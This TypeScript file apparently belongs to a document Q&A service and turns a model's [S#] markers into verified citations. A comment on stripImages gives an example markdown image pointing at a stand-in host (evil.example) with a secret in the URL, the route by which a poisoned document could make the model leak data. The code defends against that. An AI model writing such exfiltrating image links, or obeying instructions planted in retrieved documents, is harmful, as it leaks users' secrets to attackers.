import { pageLabel } from './prompt';
import type { RetrievedChunk } from './retrieval.service';

export interface Citation {
  /** Marker used in the answer text, e.g. "S2" for "[S2]". */
  marker: string;
  chunkId: string;
  documentId: string;
  documentName: string;
  version: number;
  pageStart: number | null;
  pageEnd: number | null;
  /** Human-readable form: "Employment Contract.pdf, Page 4". */
  label: string;
  snippet: string;
}

const SNIPPET_LENGTH = 280;

/**
 * Markdown images are an exfiltration channel: a poisoned document can make the model write
 * `![x](https://evil.example/c?d=<secret>)`, and the browser would fetch it with no click.
 * Answers never need images, so they are removed (alt text is kept as plain text).
 */
export function stripImages(text: string): string {
  return text
    .replace(/!\[([^\]]*)\]\([^)]*\)/g, '$1')
    .replace(/!\[([^\]]*)\]\[[^\]]*\]/g, '$1')
    .replace(/<img\b[^>]*>/gi, '');
}

export function toCitation(chunk: RetrievedChunk, index: number): Citation {
  const text = chunk.content.replace(/\s+/g, ' ').trim();
  return {
    marker: `S${index + 1}`,
    chunkId: chunk.id,
    documentId: chunk.documentId,
    documentName: chunk.documentName,
    version: chunk.version,
    pageStart: chunk.pageStart,
    pageEnd: chunk.pageEnd,
    label: `${chunk.documentName}, ${pageLabel(chunk)}`,
    snippet: text.length > SNIPPET_LENGTH ? `${text.slice(0, SNIPPET_LENGTH).trimEnd()}…` : text,
  };
}

/**
 * Turn the model's `[S#]` markers into verified citations.
 *
 * The model is only ever allowed to cite by source id. Page numbers and
 * document names are attached HERE, from the chunks that were actually
 * retrieved for this question — so a citation cannot point at a page, a
 * document or another user's data that retrieval did not return. Markers that
 * do not match a retrieved chunk are removed from the text.
 */
export function resolveCitations(answer: string, chunks: RetrievedChunk[]): { content: string; citations: Citation[] } {
  // Models sometimes use parentheses or groups: "(S1)", "(S1, S2)", "[S1, S2]" -> "[S1][S2]".
  const normalised = stripImages(answer).replace(/[[(]\s*(S\d+(?:\s*[,;&]\s*S\d+)*)\s*[\])]/gi, (_match, group: string) =>
    group
      .split(/\s*[,;&]\s*/)
      .map((id) => `[${id.toUpperCase()}]`)
      .join(''),
  );

  const cited = new Map<string, Citation>();
  const content = normalised
    .replace(/\[\s*S(\d+)\s*\]/gi, (_match, digits: string) => {
      const index = Number(digits) - 1;
      const chunk = chunks[index];
      if (!chunk) return ''; // hallucinated id: drop it
      const marker = `S${index + 1}`;
      if (!cited.has(marker)) cited.set(marker, toCitation(chunk, index));
      return `[${marker}]`;
    })
    .replace(/[ \t]+([.,;:])/g, '$1')
    .replace(/[ \t]{2,}/g, ' ');

  return { content, citations: [...cited.values()] };
}
